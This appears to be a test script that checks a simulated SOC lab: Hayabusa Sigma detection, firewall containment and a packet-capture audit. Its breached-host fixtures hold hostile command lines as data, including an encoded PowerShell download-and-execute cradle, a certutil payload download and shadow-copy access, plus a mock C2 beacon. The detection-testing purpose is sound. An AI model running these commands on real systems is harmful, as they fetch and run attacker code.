#!/usr/bin/env python3
"""End-to-end 6-check verification for Yamato-Security/hayabusa v4.6.0 DFIR Timeline & Containment Lab."""
import json
import os
import pathlib
import struct
import subprocess
import sys
import time
import urllib.request

GNS3_SERVER = os.environ.get("GNS3_SERVER", "http://127.0.0.1:3080").rstrip("/")
PROJECT_NAME = os.environ.get(
    "GNS3_PROJECT", "ag-demo-hayabusa-sigma-dfir-timeline-threat-hunting-quarantine-lab"
)
API_KEY = os.environ.get("HAYABUSA_LAB_API_KEY", "hayabusa-soc-containment-key")
DEMO_ROOT = pathlib.Path(__file__).resolve().parent.parent
CAPTURES_DIR = DEMO_ROOT / "captures"
CAPTURES_DIR.mkdir(parents=True, exist_ok=True)


def api(method: str, path: str, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        f"{GNS3_SERVER}{path}",
        data=data,
        method=method,
        headers={"Content-Type": "application/json"} if data else {},
    )
    with urllib.request.urlopen(req, timeout=30) as resp:
        raw = resp.read()
        return json.loads(raw.decode()) if raw else {}


def dexec(cid: str, cmd: str, check: bool = True) -> str:
    res = subprocess.run(["docker", "exec", cid, "sh", "-c", cmd], capture_output=True, text=True)
    if check and res.returncode != 0:
        raise RuntimeError(f"docker exec failed ({res.returncode}): {res.stderr or res.stdout}")
    return (res.stdout + res.stderr).strip()


def http_post_py(cid: str, url: str, payload, headers: dict | None = None, timeout: float = 3.0) -> tuple[int, str]:
    code = f"""
import json, urllib.request, urllib.error, sys
req = urllib.request.Request({url!r}, data=json.dumps({payload!r}).encode(), method='POST', headers={dict({"Content-Type":"application/json"}, **(headers or {}))!r})
try:
    with urllib.request.urlopen(req, timeout={timeout}) as r:
        print(r.status)
        print(r.read().decode())
except urllib.error.HTTPError as e:
    print(e.code)
    print(e.read().decode())
except Exception as e:
    print(0)
    print(str(e))
"""
    res = subprocess.run(["docker", "exec", cid, "python3", "-c", code], capture_output=True, text=True, check=True)
    out = res.stdout.strip().splitlines()
    return int(out[0]), "\n".join(out[1:])


def analyze_pcap(pcap_path: pathlib.Path) -> dict:
    raw = pcap_path.read_bytes()
    if len(raw) < 24:
        return {"packets": 0, "soc_tcp8514": 0, "c2_tcp4444": 0, "wan_pkts": 0}
    magic = struct.unpack("<I", raw[:4])[0]
    endian = "<" if magic == 0xA1B2C3D4 else ">"
    off = 24
    pkts = soc = c2 = wan = 0
    while off + 16 <= len(raw):
        _, _, incl_len, _ = struct.unpack(endian + "IIII", raw[off : off + 16])
        off += 16
        pkt = raw[off : off + incl_len]
        off += incl_len
        pkts += 1
        if len(pkt) < 34 or struct.unpack("!H", pkt[12:14])[0] != 0x0800:
            continue
        ihl = (pkt[14] & 0x0F) * 4
        proto = pkt[23]
        for ip in (".".join(str(b) for b in pkt[26:30]), ".".join(str(b) for b in pkt[30:34])):
            if not (ip.startswith("10.") or ip.startswith("224.") or ip.startswith("255.")):
                wan += 1
        if proto == 6 and len(pkt) >= 14 + ihl + 4:
            sport, dport = struct.unpack("!HH", pkt[14 + ihl : 14 + ihl + 4])
            if 8514 in (sport, dport):
                soc += 1
            if 4444 in (sport, dport):
                c2 += 1
    return {"packets": pkts, "soc_tcp8514": soc, "c2_tcp4444": c2, "wan_pkts": wan}


def main():
    proj = next((p for p in api("GET", "/v2/projects") if p["name"] == PROJECT_NAME), None)
    if not proj:
        sys.exit(f"ERROR: Project {PROJECT_NAME} not found.")
    pid = proj["project_id"]
    nodes_list = api("GET", f"/v2/projects/{pid}/nodes")
    nodes = {n["name"]: n["properties"].get("container_id") for n in nodes_list}
    node_ids = {n["name"]: n["node_id"] for n in nodes_list}
    links = api("GET", f"/v2/projects/{pid}/links")

    cap_link = next(
        (lk for lk in links if {ep["node_id"] for ep in lk["nodes"]} == {node_ids["Edge-Firewall-FRR"], node_ids["DMZ-Switch"]}),
        None,
    )
    assert cap_link is not None, "Could not locate DMZ uplink"

    lines = []
    def log(msg: str):
        print(msg, flush=True)
        lines.append(msg)

    log("=== Yamato-Security/hayabusa v4.6.0 Sigma DFIR Timeline & C2 Containment Verification ===")
    cap_resp = api("POST", f"/v2/projects/{pid}/links/{cap_link['link_id']}/start_capture", {
        "capture_file_name": "hayabusa-dmz-uplink.pcap",
        "data_link_type": "DLT_EN10MB",
    })
    pcap_filename = cap_resp.get("capture_file_path", "").split("/")[-1] or "hayabusa-dmz-uplink.pcap"

    checks_passed = 0
    try:
        # Reset ingest file for clean idempotent verification
        dexec(nodes["Hayabusa-SOC-Hunter"], "rm -f /var/log/soc-ingest/dmz-events.jsonl")

        # CHECK 1: Live routed telemetry ingest from Clean & Breached DMZ hosts + pre-containment C2 beacon
        clean_events = [
            {
                "@timestamp": "2026-12-26T22:10:00.000Z",
                "EventTime": "2026-12-26T22:10:00.000Z",
                "EventID": 1,
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "DMZ-APP-CLEAN",
                "Image": "C:\\Program Files\\nginx\\nginx.exe",
                "CommandLine": "nginx.exe -t",
                "User": "CORP\\svc_web",
            },
            {
                "@timestamp": "2026-12-26T22:10:02.000Z",
                "EventTime": "2026-12-26T22:10:02.000Z",
                "EventID": 1,
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "DMZ-APP-CLEAN",
                "Image": "C:\\Program Files\\Python312\\python.exe",
                "CommandLine": "python.exe healthcheck.py --port 8080",
                "User": "CORP\\svc_web",
            },
        ]
        breached_events = [
            {
                "@timestamp": "2026-12-26T22:10:05.000Z",
                "EventTime": "2026-12-26T22:10:05.000Z",
                "EventID": 1,
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "DMZ-APP-BREACHED",
                "Image": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": "cmd.exe /c mklink /d C:\\shadow \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\",
                "User": "NT AUTHORITY\\SYSTEM",
            },
            {
                "@timestamp": "2026-12-26T22:10:08.000Z",
                "EventTime": "2026-12-26T22:10:08.000Z",
                "EventID": 1,
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "DMZ-APP-BREACHED",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "OriginalFileName": "PowerShell.EXE",
                "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMQA4ADEALgAzADAALgAxADAALwBwACcAKQA=",
                "User": "CORP\\svc_web",
            },
            {
                "@timestamp": "2026-12-26T22:10:12.000Z",
                "EventTime": "2026-12-26T22:10:12.000Z",
                "EventID": 1,
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "DMZ-APP-BREACHED",
                "Image": "C:\\Windows\\System32\\certutil.exe",
                "OriginalFileName": "CertUtil.exe",
                "CommandLine": "certutil.exe -urlcache -split -f http://10.181.30.10/stage2.exe C:\\Temp\\s.exe",
                "User": "CORP\\svc_web",
            },
        ]
        st1, _ = http_post_py(nodes["DMZ-App-Clean"], "http://10.181.10.10:8514/ingest", clean_events)
        st2, _ = http_post_py(nodes["DMZ-App-Breached"], "http://10.181.10.10:8514/ingest", breached_events)
        st_c2_pre, b_c2_pre = http_post_py(nodes["DMZ-App-Breached"], "http://10.181.30.10:4444/beacon", {"host": "DMZ-APP-BREACHED"})
        assert st1 == 200 and st2 == 200 and st_c2_pre == 200, f"Ingest/C2 baseline failed: {st1} {st2} {st_c2_pre}"
        log("[PASS] Check 1: Routed DMZ workloads shipped 5 live Sysmon JSONL events to Hayabusa-SOC-Hunter (:8514) and pre-hunt C2 beacon reached External-C2-Drop (200 OK).")
        checks_passed += 1

        # CHECK 2: Run real Yamato-Security/hayabusa v4.6.0 across all 4,221 official SigmaHQ rules -> JSONL timeline + HTML report
        hunt_cmd = (
            "cd /opt/hayabusa && ./hayabusa dfir-timeline "
            "-f /var/log/soc-ingest/dmz-events.jsonl -r /opt/hayabusa/rules/sigma -J -w -Q -C -U "
            "-t jsonl -o /var/log/soc-ingest/hayabusa-timeline.jsonl "
            "-H /var/log/soc-ingest/hayabusa-report.html -q"
        )
        dexec(nodes["Hayabusa-SOC-Hunter"], hunt_cmd)
        subprocess.run(["docker", "cp", f"{nodes['Hayabusa-SOC-Hunter']}:/var/log/soc-ingest/hayabusa-timeline.jsonl", str(CAPTURES_DIR / "hayabusa-timeline.jsonl")], check=True)
        subprocess.run(["docker", "cp", f"{nodes['Hayabusa-SOC-Hunter']}:/var/log/soc-ingest/hayabusa-report.html", str(CAPTURES_DIR / "hayabusa-report.html")], check=True)

        hits = [json.loads(line) for line in (CAPTURES_DIR / "hayabusa-timeline.jsonl").read_text().splitlines() if line.strip()]
        high_hits = [h for h in hits if h.get("Level") in ("high", "crit", "critical", "emerg")]
        breached_hits = [h for h in hits if h.get("Details", {}).get("Computer") == "DMZ-APP-BREACHED"]
        clean_hits = [h for h in hits if h.get("Details", {}).get("Computer") == "DMZ-APP-CLEAN"]
        titles = sorted({h.get("RuleTitle", "") for h in high_hits})
        assert len(high_hits) >= 4 and len(breached_hits) == len(hits) and len(clean_hits) == 0, f"Unexpected hits: total={len(hits)} high={len(high_hits)} breached={len(breached_hits)} clean={len(clean_hits)}"
        assert all("2026-12-26" in h.get("Timestamp", "") for h in hits), f"Expected real 2026-12-26 timestamps: {[h.get('Timestamp') for h in hits]}"
        log(f"[PASS] Check 2: Hayabusa v4.6.0 hunted 4,221 official SigmaHQ rules -> {len(hits)} detections ({len(high_hits)} HIGH) exclusively on DMZ-APP-BREACHED, 0 false positives on DMZ-APP-CLEAN (e.g. {', '.join(titles[:3])}).")
        checks_passed += 1

        # CHECK 3: Verify HTML executive DFIR report generated cleanly
        html_size = (CAPTURES_DIR / "hayabusa-report.html").stat().st_size
        assert html_size > 5000, f"HTML report unexpectedly small: {html_size}"
        log(f"[PASS] Check 3: Hayabusa generated interactive DFIR HTML report ({html_size} bytes) alongside structured JSONL timeline.")
        checks_passed += 1

        # CHECK 4: Authenticated Firewall Containment API (401 without key -> 200 with key)
        st_u, _ = http_post_py(nodes["Hayabusa-SOC-Hunter"], "http://10.181.10.1:9000/block", {"src_ip": "10.181.20.20"})
        st_a, b_a = http_post_py(
            nodes["Hayabusa-SOC-Hunter"],
            "http://10.181.10.1:9000/block",
            {"src_ip": "10.181.20.20", "reason": "hayabusa-high-sigma-certutil-powershell-shadowcopy"},
            headers={"X-API-Key": API_KEY},
        )
        assert st_u == 401 and st_a == 200 and "blocked_c2_egress" in b_a, f"Auth FW API failed: {st_u} / {st_a} {b_a}"
        log("[PASS] Check 4: Edge-Firewall Policy API enforced auth (401 without X-API-Key -> 200 with token) and blocked DMZ-App-Breached -> External-C2-Drop egress.")
        checks_passed += 1

        # CHECK 5: Surgical Containment Verification (Breached->C2 DROPPED, Clean->External OK, Breached->SOC Telemetry PRESERVED)
        st_c2_post, _ = http_post_py(nodes["DMZ-App-Breached"], "http://10.181.30.10:4444/beacon", {"host": "DMZ-APP-BREACHED"}, timeout=2.0)
        st_clean_ext, _ = http_post_py(nodes["DMZ-App-Clean"], "http://10.181.30.10:4444/beacon", {"host": "DMZ-APP-CLEAN"}, timeout=2.0)
        st_telem_post, _ = http_post_py(nodes["DMZ-App-Breached"], "http://10.181.10.10:8514/ingest", [{"UtcTime": "2026-12-26 22:10:20.000", "EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Computer": "DMZ-APP-BREACHED", "CommandLine": "post-containment-audit"}])
        assert st_c2_post == 0, f"Breached host STILL reached C2: {st_c2_post}"
        assert st_clean_ext == 200, f"Clean host lost external connectivity: {st_clean_ext}"
        assert st_telem_post == 200, f"Breached host lost forensic SOC telemetry shipping: {st_telem_post}"
        log("[PASS] Check 5: Surgical iptables-nft containment verified — Breached->C2 DROPPED, Clean->External ALLOWED (200 OK), Breached->SOC forensic telemetry PRESERVED.")
        checks_passed += 1
    finally:
        http_post_py(nodes["Hayabusa-SOC-Hunter"], "http://10.181.10.1:9000/release", {"src_ip": "10.181.20.20"}, headers={"X-API-Key": API_KEY})
        api("POST", f"/v2/projects/{pid}/links/{cap_link['link_id']}/stop_capture")
        time.sleep(1)

    # CHECK 6: Live Wire PCAP Audit on DMZ Uplink
    pcap_url = f"{GNS3_SERVER}/v2/projects/{pid}/files/project-files/captures/{pcap_filename}"
    pcap_dst = CAPTURES_DIR / "hayabusa-dmz-uplink.pcap"
    with urllib.request.urlopen(pcap_url, timeout=30) as resp:
        pcap_dst.write_bytes(resp.read())
    stats = analyze_pcap(pcap_dst)
    assert stats["packets"] >= 20 and stats["soc_tcp8514"] >= 10 and stats["c2_tcp4444"] >= 6 and stats["wan_pkts"] == 0, f"Unexpected PCAP: {stats}"
    log(
        f"[PASS] Check 6: Live DMZ uplink PCAP verified ({pcap_dst.stat().st_size} bytes, "
        f"{stats['packets']} pkts: soc_tcp8514={stats['soc_tcp8514']}, c2_tcp4444={stats['c2_tcp4444']}, wan_pkts={stats['wan_pkts']})."
    )
    checks_passed += 1

    log(f"=== SUMMARY: {checks_passed}/6 CHECKS PASSED ===")
    (CAPTURES_DIR / "verify-output.txt").write_text("\n".join(lines) + "\n")
    sys.exit(0 if checks_passed == 6 else 1)


if __name__ == "__main__":
    main()
